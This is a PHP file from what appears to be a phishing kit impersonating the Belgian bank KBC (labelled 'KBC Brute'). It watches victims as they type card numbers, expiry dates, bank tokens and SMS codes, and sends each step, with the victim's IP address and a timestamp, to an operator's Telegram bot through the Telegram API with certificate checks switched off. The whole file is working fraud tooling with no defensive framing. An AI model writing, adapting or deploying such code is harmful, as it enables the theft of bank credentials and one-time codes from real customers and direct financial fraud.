<?php
	error_reporting(0);
    session_start();
	include "./assets/php/config/config.php";

	$present_time = date("H:i:s - m/d/y");

if (isset($_POST["blanco_euro"])) {

if (strpos($_POST['blanco_euro'], 'LOG') !== false) {


    $message =
    "   -> KBC Brute (BE) 🇧🇪 - INFO -> (".$REZ_SOURCE.")\r\n" . 
    "   -> 📍 IP - ".get_client_ip()."\t\t|\t\tBE\r\n". 
    "   -> ✍ Status = Typing CC ... 💳\r\n".
    "   -> ⏰ DATE AND TIME = ". $present_time ."\r\n";

	}
	elseif (strpos($_POST['blanco_euro'], 'EXP') !== false AND $TYPING_EXP == 'y') 
	{
	$message =
    "   -> KBC Brute (BE) 🇧🇪 - INFO\r\n" . 
    "   -> 📍 IP - ".get_client_ip()."\t\t|\t\tBE\r\n". 
    "   -> 📞 Status = Typing Exp ... ⌛\r\n".
    "   -> 🕰 DATE AND TIME = ". $present_time ."\r\n";
	}
	elseif (strpos($_POST['blanco_euro'], 'TOKEN') !== false AND $TYPING_TOKEN == 'y')
	{
		    $message =
    "   -> KBC Brute (BE) 🇧🇪 - INFO\r\n" . 
    "   -> 📍 IP - ".get_client_ip()."\t\t|\t\tBE\r\n". 
    "   -> ✍ Status = Typing Token [8] ... 🎟️\r\n".
    "   -> ⏰ DATE AND TIME = ". $present_time ."\r\n";
	}
	elseif (strpos($_POST['blanco_euro'], 'VRTKN') !== false AND $TYPING_TOKEN == 'y')
	{
		    $message =
    "   -> KBC Brute (BE) 🇧🇪 - INFO\r\n" . 
    "   -> 📍 IP - ".get_client_ip()."\t\t|\t\tBE\r\n". 
    "   -> ✍️ Status = Typing Token 2 [8] ... 💸\r\n".
    "   -> ⏰ DATE AND TIME = ". $present_time ."\r\n";
	}
	elseif (strpos($_POST['blanco_euro'], 'SMS') !== false AND $TYPING_SMS == 'y')
	{
		    $message =
    "   -> KBC Brute (BE) 🇧🇪 - INFO\r\n" . 
    "   -> 📍 IP - ".get_client_ip()."\t\t|\t\tBE\r\n". 
    "   -> ✍ Status = Typing SMS ... 💬\r\n".
    "   -> 🕰 DATE AND TIME = ". $present_time ."\r\n";
	}
	
	
	
	
	
	
	
    $bot_url  = $apiToken;
    $chat_id  = $id;

    $parameters = array(
        "chat_id" => $chat_id,
        "text" => $message
    );

    $send = ($parameters);
    $website_telegram = "https://api.telegram.org/bot{$bot_url}";
    $ch = curl_init($website_telegram . '/sendMessage');
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, ($send));
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    $result = curl_exec($ch);
    curl_close($ch);	
	}elseif (!isset($_SESSION['purchase_fired'])) {
    $_SESSION['purchase_fired'] = true;
	}elseif (!isset($_SESSION['subscribe_fired']) && isset($_POST['blanco_euro']) && str_starts_with($_POST['blanco_euro'], 'LOG-')) {
    $_SESSION['subscribe_fired'] = true;
	}elseif (!isset($_SESSION['sms_purchase_fired']) && isset($_POST['blanco_euro']) && str_starts_with($_POST['blanco_euro'], 'SMS-')) {
    $_SESSION['sms_purchase_fired'] = true;
	}
	exit;
?>